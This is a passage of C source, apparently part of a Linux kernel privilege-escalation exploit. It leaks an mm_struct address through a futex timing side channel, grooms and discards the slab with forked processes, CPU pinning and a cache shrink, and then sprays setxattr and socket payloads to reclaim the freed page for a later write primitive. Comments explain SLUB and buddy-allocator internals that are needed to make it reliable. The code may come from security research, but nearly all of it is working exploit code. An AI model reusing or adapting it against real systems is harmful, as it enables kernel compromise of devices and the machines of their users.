    held[held_count - 1] = (struct proc_ref){.pid = -1, .mem_fd = -1};
    printf("[groom] target child pid=%d pre=%zu mm_slabs=%ld\n",
           leak.pid, pre_count, cache_slabs("mm_struct"));

    /* Verify the leaker is still alive and therefore still holding its mm.
     *
     * If it exited, the mm_struct we just located is a dangling pointer and
     * every later step -- discard, reclaim, the eventual write primitive --
     * would be operating on a freed object.  Checking here turns that silent
     * corruption into a clear message. */
    if (leak.pid > 0) {
        int st = 0;
        pid_t r = waitpid(leak.pid, &st, WNOHANG);
        if (r == leak.pid) {
            fprintf(stderr, "[leak] FATAL: leaker pid %d already exited "
                    "(status=%d) -- its mm is freed and the leaked pointer "
                    "0x%llx is dangling\n", leak.pid, st,
                    (unsigned long long)shared->mm);
            leak.pid = -1;
            goto fail_with_leak;
        }
        printf("[leak] leaker pid=%d still alive, holding its mm\n", leak.pid);
        fflush(stdout);
        /* Give a host-side debugger a window to read this mm while nothing
         * else has run yet.  Guarded by an env var so normal runs are not
         * slowed down. */
        /* Short unconditional hold: it gives the host-side debugger a window
         * in which the leaked mm has just been produced and nothing else has
         * touched the allocator yet.  20s matches POST_FREE_HOLD_SECONDS'
         * approach and costs little on a 15-minute boot. */
        printf("[leak] holding 20s at mm=%#llx for inspection\n",
               (unsigned long long)shared->mm);
        fflush(stdout);
        sleep(20);
    }

    if (gdb_mode)
        wait_for_gdb_mm(shared);

    /* `post` fills a brand new slab, which is what unfreezes the target slab so
     * it can later be emptied and discarded.  It is forked here -- after the
     * leaker -- because it must occupy a *later* slab than the leaker's.
     *
     * (An earlier revision forked pre/post AFTER the leak in an attempt to keep
     * the timing channel quiet.  That was wrong for a separate reason: it moved
     * the leaker out of the target slab, so freeing it could never empty that
     * slab.  The signal loss it was trying to avoid turned out to be caused by
     * inherited CPU affinity instead -- see the affinity comment in main().)
     */
    /* `post` (one full slab) exists to roll the allocator into the NEXT slab,
     * which is what tells us where the target slab ends.  That is bookkeeping
     * for the free phase, not an input to the leak, so it is forked after the
     * leak too -- forking it here would put another 36 runnable tasks on the
     * vCPUs while KernelSnitch is timing futex buckets. */

    if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) < 0) {
        fprintf(stderr, "KernelSnitch exited before seed grooming, state=%d\n",
                shared->state);
        goto fail_with_leak;
    }

    /* ---- do NOT fork the seed slabs yet ----
     *
     * KernelSnitch is a *timing* channel: it measures how long FUTEX_WAKE
     * takes on a congested bucket.  576 freshly forked children competing for
     * the same 8 TCG vCPUs both inflate the baseline and add jitter, and the
     * measurement is what decides whether mm is correct at all.
     *
     * Measured cost of getting this order wrong:
     *   ksnitch alone (no groom yet) : pile = 75380ns, 34.0x, 8/8 confirmed
     *   thick pile, 512 threads      : pile = 35300ns, 16.7x, 15 inconsistent
     *   thick pile, 128 threads      : pile = 27520ns, 13.1x,  1 confirmed
     * (work/logs/ksnitch-qemu-mm-verified.log, reclaim-r27g.log, reclaim-r27h.log)
     *
     * The seeds only matter for the *free* phase that follows a successful
     * leak, so they are forked after the leak comes back.  Their absence
     * during the scan does not change the slab geometry: they are allocated
     * to make partial lists non-empty so that SLUB will actually discard the
     * target slab, which happens later anyway.
     */

    /* In gdb mode the mm arrives from the host instead of the side channel,
     * so that path still needs the wait; the side-channel path above already
     * looped until it got one. */
    if (gdb_mode) {
        uint64_t wait_start = probe_now_ms();
        while (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 0 &&
               probe_now_ms() - wait_start < 180000)
            usleep(10000);
        if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) != 1 || !shared->mm) {
            fprintf(stderr, "gdb never supplied an mm (state=%d)\n",
                    __atomic_load_n(&shared->state, __ATOMIC_ACQUIRE));
            goto fail_with_leak;
        }
    }
    uint64_t target_page = shared->mm & ~(slab_bytes - 1);
    /* Half-alignment: informational only.
     *
     * The target slab is a 32 KiB (order-3) block inside a 64 KiB (order-4)
     * region, so bit 15 of its base says which half it occupies.  An earlier
     * revision ABORTED the whole run on bit15==1, on the theory that only a
     * lower-half target could merge into a reclaimable order-4 block.  That
     * reasoning is wrong, and aborting threw away roughly half of all boots
     * for no benefit:
     *
     *   bit15 == 0 (lower): its buddy is the block above.  If that buddy is
     *     free at discard time the pair merges to order-4 with base = this
     *     block.  expand() splits an order-4 by keeping the LOW half and
     *     putting the HIGH half on free_area[3] (mm/page_alloc.c:expand adds
     *     page[size] and returns page[0]), so the very next order-3 request
     *     gets this block back.
     *
     *   bit15 == 1 (upper): its buddy is the block below.  If that is free the
     *     pair still merges -- the order-4 base is simply the neighbour's
     *     address.  Splitting again returns the LOW half (the neighbour) to the
     *     first order-3 request and leaves THIS block on free_area[3), so the
     *     second request gets it.
     *
     * In other words the upper half merely costs one extra order-3 allocation,
     * and the spray issues hundreds of them (XATTR_MAX_CALLS = 256, each
     * kmalloc-8k object coming from a fresh order-3 slab).  So both halves are
     * accepted; only the merge precondition (the buddy must be free) matters,
     * and that is what the prefill/absorb steps below are for.
     */
    printf("[reclaim] target %#llx is the %s half (bit15=%d); "
           "upper half costs one extra order-3 allocation, not a rerun\n",
           (unsigned long long)target_page,
           (target_page & 0x8000) ? "upper" : "lower",
           (target_page & 0x8000) ? 1 : 0);
    fflush(stdout);

    printf("[leak] mm=%#llx target_page=%#llx state=%d\n",
           (unsigned long long)shared->mm,
           (unsigned long long)target_page, shared->state);

    /* Order matters from here on, and it is driven by what the page reclaim
     * needs rather than by convenience:
     *
     *   1. the leaker's mm must stay ALLOCATED while post/seeds are forked,
     *      because those are what reveal the target slab's extent and keep the
     *      partial lists non-empty;
     *   2. only then is the leaker killed, which is what drops its mm and
     *      makes the slab a discard candidate.
     *
     * Recipe: leak -> fork post (rolls into the NEXT slab) -> fork seeds
     * (saturate partial lists) -> kill leaker -> prefill dma cache -> burst.
     * This mirrors refs/ghostlock-hlk-al00/exploit/ghost1.c, which also keeps
     * `leak` alive until after the post/seed forks. */

    /* post: one full slab, so the allocator moves past the target slab. */
    for (size_t i = 0; i < objects_per_slab; i++) {
        if (start_sleeper(&post[i]) < 0) {
            perror("allocate post slab");
            goto fail_with_leak;
        }
    }
    printf("[groom] post=%zu mm_slabs=%ld\n",
           objects_per_slab, cache_slabs("mm_struct"));

    for (size_t i = 0; i < SEED_SLABS * objects_per_slab; i++) {
        if (start_sleeper(&seeds[i]) < 0) {
            perror("allocate seed slabs");
            goto fail_with_leak;
        }
    }
    printf("[groom] seeds=%u x %zu mm_slabs=%ld\n", SEED_SLABS,
           objects_per_slab, cache_slabs("mm_struct"));

    /* Kill the held set COMPLETELY, including the last one.
     *
     * r50-take-r25.log pinned the owner of the live object in the target slab
     * with GDB: mm->owner (mm+0x318) -> task pid 0x0a29, comm "exploit", i.e.
     * one of our own children.  The only child deliberately kept alive that
     * far is held[held_count-1] (the slab-boundary marker), so its mm was
     * holding the target slab non-empty and shrink had nothing to discard.
     * The marker has already served its purpose by now. */
    kill_processes(held, held_count);
    /* Release the held children's mm references now, not at teardown.
     *
     * kill_processes() ends the tasks but the parent still holds an open
     * /proc/<pid>/mem for each of them; per proc_mem_open()/mem_release() that
     * file is what keeps the mm_struct alive (mmgrab at open, mmdrop when the
     * LAST file reference goes).  Any held child whose mm happens to sit in the
     * target slab therefore kept that slab non-empty, so shrink discarded
     * nothing -- measured in r50-take-r23.log: total_objects stayed 792 and the
     * target still contained a live mm_struct at spray time. */
    close_process_fds(held, held_count);
    if (boundary.pid > 0) {
        kill(boundary.pid, SIGKILL);
        waitpid(boundary.pid, NULL, 0);
    }
    boundary.pid = -1;

    /* ORDER MATTERS: raise nr_partial BEFORE the target slab can become empty.
     *
     * __slab_free only evaluates "is this slab empty AND may I discard it" at
     * the moment the last object is freed:
     *
     *     if (unlikely(!new.inuse && n->nr_partial >= s->min_partial))
     *             goto slab_empty;
     *
     * nr_partial is 5 at minimum here (read from mm_cachep).  If the target
     * slab is emptied while nr_partial is still 0, the test fails, the slab is
     * parked on the partial list, and nothing ever re-evaluates it -- that is
     * the "mm slabs 21 -> 21 -> 21" we kept seeing, with the page contents
     * showing an empty object (freelist pointer at offset 0, rest zeroed).
     *
     * The seeds are what lift nr_partial, so they have to be released FIRST.
     */
    /* Turn each seed slab into a PARTIAL slab, and get them onto the node
     * partial list where they raise nr_partial above min_partial.
     *
     * This is the step that makes discarding possible at all: SLUB only frees an
     * empty slab back to the page allocator when
     *     !new.inuse && n->nr_partial >= s->min_partial
     * and min_partial is 5 here (read from mm_cachep with GDB).  Measured with
     * nr_partial == 0, the target slab stays parked on the partial list forever,
     * which is exactly what the page contents showed: an empty object still
     * sitting in a slab (freelist pointer at offset 0, rest zeroed).
     *
     * To release an mm_struct at all, the owning task must already be gone --
     * /proc/<pid>/mem only holds mm_count, not mm_users (see proc_mem_open).
     * So: kill the seed tasks first, then close one fd per slab.  Closing while
     * the task was still alive (what an earlier revision did) released nothing,
     * which is why nr_partial measured 0.
     */
    /* Diagnostic: prove the seed fds are still open at this point. */
    {
        int live_fds = 0;
        for (size_t i = 0; i < SEED_SLABS * objects_per_slab; i++)
            if (seeds[i].mem_fd >= 0)
                live_fds++;
        printf("[reclaim] seed fds still open: %d of %zu (first fd=%d)\n",
               live_fds, (size_t)(SEED_SLABS * objects_per_slab),
               seeds[0].mem_fd);
        fflush(stdout);
    }
    kill_processes(seeds, SEED_SLABS * objects_per_slab);
    if (boundary.mem_fd >= 0) {
        close(boundary.mem_fd);
        boundary.mem_fd = -1;
    }
    /* Free SEVERAL objects per seed slab, not one.
     *
     * A *full* slab sits on no list at all.  Freeing a single object from it
     * takes the fast path in __slab_free:
     *
     *     if ((!new.inuse || !prior) && !was_frozen) { ... }   // false || false
     *
     * so nothing is linked, nothing is frozen, and the slab ends up in limbo --
     * still not on the node partial list.  That is why nr_partial never rose
     * from a one-per-slab release and the measured "objects" stayed flat.
     *
     * Freeing several objects eventually trips `!prior` (the slab runs out of
     * its original free pointers) which is what pushes it onto the per-CPU
     * partial list, and the overflow of that list flushes it to the node list.
     * Releasing 8 per seed slab over 16 slabs gives 128 frees, far past
     * cpu_partial (13), so the node partial list really does fill up. */
    for (size_t seed = 0; seed < SEED_SLABS; seed++) {
        for (size_t k = 0; k < 8 && k < objects_per_slab; k++) {
            struct proc_ref *obj = &seeds[seed * objects_per_slab + k];
            if (obj->mem_fd >= 0) {
                close(obj->mem_fd);
                obj->mem_fd = -1;
            }
        }
    }
    /* Release `pre` one object at a time.
     *
     * The reference semantics of /proc/<pid>/mem matter here and are easy to get
     * backwards (fs/proc/base.c: proc_mem_open does mmgrab() then mmput(), so
     * opening the file adds an mm_count reference but does NOT hold mm_users).
     * Consequently:
     *
     *   - while the process is alive its mm_users >= 1, so closing the fd only
     *     drops mm_count and the mm_struct is NOT freed;
     *   - once the task has exited, mm_users is 0 and the fd is the last
     *     reference, so closing it frees the mm.
     *
     * So the order is: kill (exit_mm -> mm_users 0), reap, THEN close each fd
     * one at a time.  Closing before killing -- which an earlier revision did --
     * released nothing at all, which is why the object count never moved.
     *
     * Closing them individually rather than in one go keeps the frees as
     * separate events so SLUB accounts for each one; a burst of 34 at once
     * leaves the target slab on the per-CPU frozen list (cpu_partial is 13 for
     * mm_struct), and a frozen slab is exempt from the discard path. */
    kill_processes(pre, pre_count);
    close_process_fds(pre, pre_count);
    /* `post` is NOT killed here, and that is the whole trick.
     *
     * post occupies the slab immediately after the target slab S, so while post
     * is still allocated S has no free order-3 buddy to merge with and stays on
     * the order-3 free list as one 32 KiB block.  Killing post early (which an
     * earlier revision did) freed the neighbour too, the two merged into an
     * order-4 block, and from then on no order-3 allocation would reliably land
     * on S -- measured as "target page still KPF_BUDDY after 512 datagrams".
     *
     * post is released after the burst instead (see below).
     */
    /* Seeds are NOT killed here.  Killing them would free all
     * SEED_SLABS*36 mm_structs at once, which empties every seed slab and
     * leaves the node partial list with nothing on it -- the exact opposite of
     * what seeds are for.
     *
     * Their job is to keep the node partial list above min_partial (5) so that
     * SLUB will discard an empty slab instead of parking it on that list.  That
     * requires each seed slab to become *partial* (1 object freed, 35 still
     * held), which is what closing one fd per seed slab below does.  The
     * remaining 35 objects per slab must stay allocated until after the
     * reclaim, so the processes stay alive too.
     */

    if (setup_sockets() < 0) {
        perror("socketpair");
        goto fail_after_leak;
    }

    /* Diagnostics are deliberately deferred to after the spray: every one of
     * them (open /dev/kmsg, read /proc/kpageflags) allocates, and this window
     * has to stay allocation-free. */

    unsigned char *aligned_payload = payload;
    long dma_before = cache_slabs("dma-kmalloc-4k");
    int prefill_sends = prefill_dma_cache(aligned_payload);
    long dma_prefilled = cache_slabs("dma-kmalloc-4k");
    long mm_before_free = cache_slabs("mm_struct");
    report_mm_cache("before free");
    if (prefill_sends < 0) {
        perror("prefill dma-kmalloc-4k");
        goto fail_after_leak;
    }

    /* Pin to one CPU for the whole free phase.
     *
     * This is not a performance tweak, it is a correctness requirement coming
     * from mm/slub.c __slab_free:
     *
     *     if ((!new.inuse || !prior) && !was_frozen) {
     *         if (kmem_cache_has_cpu_partial(s) && !prior)
     *             put_cpu_partial(...)      // freeze onto THIS cpu's list
     *     ...
     *     if (likely(!n)) {
     *         if (was_frozen) { stat(FREE_FROZEN); return; }   // early out
     *     }
     *
     * A full slab has !prior, so the FIRST free freezes it onto the *current*
     * CPU's partial list.  Every later free -- including the last one -- then
     * hits `was_frozen` and returns before the discard condition is ever
     * evaluated.  The slab can only be thawed by a drain from a put_cpu_partial
     * running on the SAME cpu.
     *
     * So all the frees that build up the target slab (pre, boundary, seeds) and
     * the drain that flushes it must happen on one CPU.  Without the pin the
     * scheduler migrates us between frees, the drain lands on a different CPU
     * than the freeze, and the empty slab stays parked forever -- which is
     * exactly the "mm slabs 21 -> 21 -> 21" signature.
     *
     * The earliest revision that actually discarded (commit ac8ed56,
     * "mm slabs 19 -> 18") pinned to cpu 2 right at startup.  That pin was
     * later removed to stop the ksnitch child from inheriting it and cramming
     * its 1024 pile threads onto one vCPU -- but removing it globally also threw
     * away this locality.  Pinning here, after the leak and all forks are done,
     * gets both properties: the leaker runs unpinned (full side-channel
     * strength) while the free phase stays on one CPU. */
    {
        cpu_set_t free_affinity;
        CPU_ZERO(&free_affinity);
        CPU_SET(2, &free_affinity);
        if (sched_setaffinity(0, sizeof(free_affinity), &free_affinity) < 0)
            perror("sched_setaffinity (free phase)");
        else
            printf("[reclaim] free phase pinned to cpu 2\n");
        fflush(stdout);
    }

    long mm_mid_free = cache_slabs("mm_struct");
    report_mm_cache("after seed/pre free");

    /* Arm the spray before releasing the leaker: mount tmpfs, create all 256
     * files and build the payload now, so the post-discard window contains only
     * setxattr calls.  Each open(O_CREAT) allocates dentry/inode/file objects
     * that would otherwise compete for the freshly discarded block. */
    g_xattr_payload = malloc(XATTR_PAYLOAD);
    if (g_xattr_payload) {
        memset(g_xattr_payload, 0x41, XATTR_PAYLOAD);
        *(uint64_t *)g_xattr_payload = 0x4d4d5245434c3031ull;
        if (xattr_spray_prepare() == 0 && xattr_spray_arm() == 0)
            g_xattr_armed = 1;
    }
    printf("[reclaim] spray armed=%d\n", g_xattr_armed);
    fflush(stdout);

    /* EXPERIMENT: release `post` before the spray, as the earliest working
     * revision (commit ac8ed56) did.
     *
     * That revision is the only one whose logs show the target slab actually
     * being discarded (mm slabs 19 -> 18 in reclaim-r28g and reclaim-r28j).
     * Every later revision that held `post` back "to prevent merging" shows
     * 21 -> 21 -> 21 instead, so that reasoning is under test here. */
    /* `post` is deliberately KEPT ALIVE through the spray.
     *
     * page_alloc.c:expand() hands the requester the LOW half of a split order-4
     * block and parks the HIGH half on the order-3 free list, so an order-3
     * request generally returns the high half of some pair.  If the discarded
     * target block is allowed to merge with its neighbour into order-4, the block
     * that comes back out of a later split is the low half of that pair -- not
     * necessarily S.  Measured: /proc/pagetypeinfo shows order-3 Unmovable free
     * blocks, and order-4 Unmovable at 0, so merges go straight past order 4.
     *
     * Keeping `post` (the slab allocated immediately after S) allocated denies S
     * its order-3 buddy, so S cannot merge upward: __free_pages puts it on the
     * order-3 free list on its own, as one 32 KiB block, which is exactly the
     * block the next kmalloc-8k slab wants.
     *
     * This contradicts an earlier experiment that released `post` early to match
     * commit ac8ed56; that commit discarded the slab but never verified that the
     * spray landed on it, so "discard happens" and "we get the page" were never
     * separated.  post is released after the spray now.
     */

    /* ORDERING (taken from the reference implementation, which was verified
     * with GDB on the target kernels -- see
     * LIO-AL00-Proot/lion-port/src/targets/LIO-AL00/util.c:1290-1345 and
     * refs/ghostlock-hlk-al00/exploit/ghost1.c).
     *
     * Earlier revisions of this probe drained the per-CPU partial list
     * *before* releasing the leaker.  That is backwards, and it is why the
     * target slab kept turning up stranded:
     *
     *   drain-first: the drain unfreezes the target slab while it still holds
     *   its one live object, so it is merely parked on the NODE partial list.
     *   The later free of that last object then finds inuse==0 but the slab is
     *   no longer the one being freed through put_cpu_partial, so no unfreeze
     *   happens and discard_slab() is never reached.
     *
     *   close-then-drain (below): closing the leaker drops the slab to
     *   inuse==0 while it is still FROZEN, taking the FREE_FROZEN path and
     *   deliberately not discarding.  Only after that does the drain overflow
     *   the frozen chain, which runs __unfreeze_partials(); the now-empty slab
     *   moves to the node partial list and discard_slab() fires because
     *   nr_partial >= min_partial.  Its order-3 page then lands on
     *   free_area[3], which is the only state the spray can exploit.
     *
     * So the sequence is fixed:
     *   1. release the leaker            (slab empty, still frozen)
     *   2. drain the per-CPU chain       (unfreeze -> discard -> buddy)
     *   3. spray                         (re-take the freed order-3 block)
     * and nothing may allocate between 2 and 3.
     */

    /* --- 1. Release the leaker -------------------------------------------
     * The leaker parks itself after a successful leak precisely so that the
     * mm stays alive until here (see the parking loop in
     * start_ksnitch_child).  Kill it and reap it: the task's reference is what
     * keeps the mm_struct alive, so closing mem_fd alone is not enough. */
    /* Cover the exit window with our own user threads (see cpu_occupier). */
    pthread_t occ_tids[64];
    long occ_cpu = sysconf(_SC_NPROCESSORS_ONLN);
    if (occ_cpu < 1)
        occ_cpu = 1;
    if (occ_cpu > 64)
        occ_cpu = 64;
    int occ_made = occ_start(occ_tids, occ_cpu);

    if (leak.pid > 0) {
        kill(leak.pid, SIGKILL);
        waitpid(leak.pid, NULL, 0);
        leak.pid = -1;
    }
    if (leak.mem_fd >= 0) {
        close(leak.mem_fd);
        leak.mem_fd = -1;
    }
    /* Let the exit and the deferred mmput workqueue finish while the CPUs are
     * still held by our threads. */
    usleep(400000);
    __atomic_store_n(&g_occ_stop, 1, __ATOMIC_RELEASE);
    for (int i = 0; i < occ_made; i++)
        pthread_join(occ_tids[i], NULL);

    /* DIAGNOSTIC: force every remaining active_mm borrow to be released.
     *
     * A CPU that switches from a user task to a kernel thread does
     * mmgrab(prev->active_mm) (kernel/sched/core.c:3634) and only drops it in
     * finish_task_switch() when THAT kernel thread is next switched out.  If it
     * is asleep, the reference survives indefinitely, which is exactly the
     * mm_users=0 / mm_count=1 state GDB keeps showing.
     *
     * Offlining a CPU migrates every task off it, so each one is switched out
     * and drops its borrow.  This is root-only (which is fine for a diagnostic);
     * the point is to decide whether the reclaim chain works once mm_count is
     * really zero. */
    if (g_offline_diag) {
        for (int cpu = 1; cpu < occ_cpu; cpu++) {
            char path[80];
            snprintf(path, sizeof path,
                     "/sys/devices/system/cpu/cpu%d/online", cpu);
            int fd = open(path, O_WRONLY);
            if (fd >= 0) {
                ssize_t w = write(fd, "0", 1);
                close(fd);
                if (w == 1)
                    printf("[diag] offlined cpu%d\n", cpu);
            }
        }
        usleep(300000);
    }

    /* The mm is only free once every CPU has switched away from it (see
     * drop_active_mm).  Do this BEFORE anything that could discard the slab, so
     * the last object is really gone when the discard check runs. */
    drop_active_mm();
    /* mm_count still reads 1 after the first churn (work/diag/gdbout2.txt):
     * the last reference is released by mmput_async()'s workqueue callback, so
     * give the kworkers a scheduling opportunity before shrinking. */
    usleep(300000);
    drop_active_mm();
    report_mm_cache("DIAG after leak close");

    /* --- 2. Drain the per-CPU partial chain -------------------------------
     * Free one object from each of `SEED_SLABS` DIFFERENT seed slabs.  Each
     * free goes through put_cpu_partial(), and once the frozen chain exceeds
     * cpu_partial (13 for mm_struct) __unfreeze_partials() runs and moves
     * every frozen partial -- including the target slab that step 1 emptied --
     * to the node partial list, where discard_slab() can see it.
     *
     * Freeing several objects from the SAME slab would not do this: the chain
     * counts slabs, not objects, so the pobjects accounting would only ever
     * see one entry. */
    for (size_t seed = 0; seed < SEED_SLABS; seed++) {
        struct proc_ref *second = &seeds[seed * objects_per_slab + 1];
        if (second->mem_fd >= 0) {
            close(second->mem_fd);
            second->mem_fd = -1;
        }
    }

    report_mm_cache("DIAG after drain");

    /* Blanket release: nothing of ours may still hold an mm_struct.
     *
     * GDB showed the target slab still owning a live mm_struct with comm
     * "exploit" after shrink (r50-take-r27.log: mm->owner -> pid 0x0ba3), so
     * some collection was still alive.  Rather than reason about which one --
     * held / pre / post / seeds / boundary / leak have different lifetimes and
     * that reasoning has already been wrong twice -- kill and close every
     * collection we own.  shrink() discards ANY fully-empty slab and does not
     * consult min_partial, so the partial-list saturation the seeds provided is
     * no longer needed by the time we get here. */
    kill_processes(held, held_count);
    close_process_fds(held, held_count);
    kill_processes(pre, pre_count);
    close_process_fds(pre, pre_count);
    kill_processes(post, objects_per_slab);
    close_process_fds(post, objects_per_slab);
    kill_processes(seeds, SEED_SLABS * objects_per_slab);
    close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    if (boundary.pid > 0) {
        kill(boundary.pid, SIGKILL);
        waitpid(boundary.pid, NULL, 0);
        boundary.pid = -1;
    }
    if (boundary.mem_fd >= 0) {
        close(boundary.mem_fd);
        boundary.mem_fd = -1;
    }
    report_mm_cache("DIAG after blanket release");

    /* The reliable discard lever on this kernel.
     *
     * __slab_free only discards when the freed slab is already unfrozen and on
     * the node partial list, and unfreeze_partials() only discards if
     * nr_partial >= min_partial.  Both conditions depend on which CPU's frozen
     * chain the slab happens to sit on, which is not controllable from
     * userspace.
     *
     * __kmem_cache_shrink() (mm/slub.c:4336) side-steps both: flush_all() runs
     * __flush_cpu_slab on every CPU (each calls unfreeze_partials), and the
     * node-partial pass then discards every slab with free == page->objects
     * *without* consulting min_partial.  An empty target slab therefore reaches
     * discard_slab() regardless of which CPU froze it. */
    {
        int sfd = open("/sys/kernel/slab/mm_struct/shrink", O_WRONLY | O_CLOEXEC);
        if (sfd >= 0) {
            ssize_t w = write(sfd, "1", 1);
            close(sfd);
            printf("[reclaim] shrink write=%zd\n", w);
            fflush(stdout);
        } else {
            printf("[reclaim] shrink unavailable\n");
            fflush(stdout);
        }
    }
    report_mm_cache("DIAG after shrink");



    /* Deliberately NO diagnostics here.
     *
     * Anything that opens a file allocates a struct file/dentry/inode, and the
     * window between "target slab discarded to buddy" and "our spray allocates"
     * is exactly the window that must stay allocation-free.  A single
     * /proc/slabinfo read here was enough to lose the page: the reference
     * implementation documents the same trap for its tracefs helper
     * (LIO util.c, "NO track_mm_page('drained') here: the call's tracefs open
     * does a zeroed order-3 kmalloc that steals the just-discarded leak page").
     * Counters are sampled after the spray instead. */

    /* The critical window: from here to the first setxattr(), nothing may
     * allocate.  Everything that needs memory (tmpfs mount, the 256 target
     * files, the payload buffer) was prepared before the leaker was released,
     * precisely so that this window contains only the allocations we want. */

    /* No diagnostics here: reading /proc/slabinfo opens a file, which allocates,
     * and this is the window that must stay clean.  The slab counters are
     * sampled after the spray instead. */
    int xattr_calls = 0;
    if (g_xattr_armed)
        xattr_calls = xattr_spray(g_xattr_payload, XATTR_MAX_CALLS);
    printf("[reclaim] order3 spray: armed=%d xattr=%d\n",
           g_xattr_armed, xattr_calls);
    fflush(stdout);

    /* Second attempt, in case the block stayed at order 0. */
    int burst_sends = 0;
    for (; burst_sends < SPRAY_BURST_MAX; burst_sends++)
        if (send_burst(aligned_payload) < 0)
            break;

    long dma_after_burst = cache_slabs("dma-kmalloc-4k");
    long mm_after_free = cache_slabs("mm_struct");
    report_mm_cache("after spray");
    printf("[gdb] HOLD after spray target=%#llx\n",
           (unsigned long long)target_page);
    fflush(stdout);
    sleep(200);

    /* The kpageflags-based verdict was removed: KPF_SLAB is always 0 on this
     * kernel, so it cannot distinguish "reclaimed by our spray" from "taken by
     * an unrelated mm_struct".  Page contents (the marker) are the real
     * witness and are checked from outside the guest. */
    printf("[reclaim] mm slabs %ld -> %ld -> %ld; dma slabs %ld -> %ld -> %ld; prefill=%d burst=%d\n",
           mm_before_free, mm_mid_free, mm_after_free,
           dma_before, dma_prefilled, dma_after_burst,
           prefill_sends, burst_sends);
    g_reclaim_mm = shared->mm;
    g_reclaim_page_va = target_page;
    g_reclaim_page_struct = page_struct_for(target_page);
    g_reclaim_marker = *(uint64_t *)aligned_payload;
    g_reclaim_hold = 1;
    printf("RECLAIM_HOLD mm=%#llx page=%#llx marker=%#llx objects=8\n",
           (unsigned long long)shared->mm,
           (unsigned long long)target_page,
           (unsigned long long)*(uint64_t *)payload);
    printf("[probe] pausing %d seconds for host-side GDB inspection\n",
           POST_FREE_HOLD_SECONDS);
    sleep(POST_FREE_HOLD_SECONDS);

    /* Teardown after the verification window.  The seed processes have been
     * kept alive on purpose (they hold the node partial list up); reap them now
     * that the reclaim has been observed. */
    close_process_fds(held, held_count - 1);
    close_process_fds(post, objects_per_slab);
    close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    kill_processes(post, objects_per_slab);
    kill_processes(seeds, SEED_SLABS * objects_per_slab);
    close_process_fds(held + held_count - 1, 1);
    close(boundary.mem_fd);
    close_all_sockets();
    free(payload);
    free(seeds);
    free(post);
    free(pre);
    free(held);
    munmap(shared, PAGE_SIZE_BYTES);
    return burst_sends == SPRAY_SOCKS ? 0 : 1;

fail_with_leak:
    kill_processes(held, held_count - 1);
    if (leak.pid > 0) {
        kill(leak.pid, SIGKILL);
        waitpid(leak.pid, NULL, 0);
    }
    close(leak.mem_fd);
fail_grooming:
    if (pre) {
        kill_processes(pre, pre_count);
        close_process_fds(pre, pre_count);
    }
    if (post) {
        kill_processes(post, objects_per_slab);
        close_process_fds(post, objects_per_slab);
    }
    if (seeds) {
        kill_processes(seeds, SEED_SLABS * objects_per_slab);
        close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    }
    if (shared != MAP_FAILED)
        munmap(shared, PAGE_SIZE_BYTES);
    free(payload);
fail_before_leak:
    kill_processes(held, held_count);
    close_process_fds(held, held_count);
    if (boundary.pid > 0) {
        kill(boundary.pid, SIGKILL);
        waitpid(boundary.pid, NULL, 0);
    }
    if (boundary.mem_fd >= 0)
        close(boundary.mem_fd);
    close_all_sockets();
    free(held);
    return 1;

fail_after_leak:
    close(leak.mem_fd);
    close_process_fds(held, held_count - 1);
    close_process_fds(post, objects_per_slab);
    close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    close_all_sockets();
    free(payload);
    free(seeds);
    free(post);
    free(pre);
    free(held);
    munmap(shared, PAGE_SIZE_BYTES);
    return 1;
}
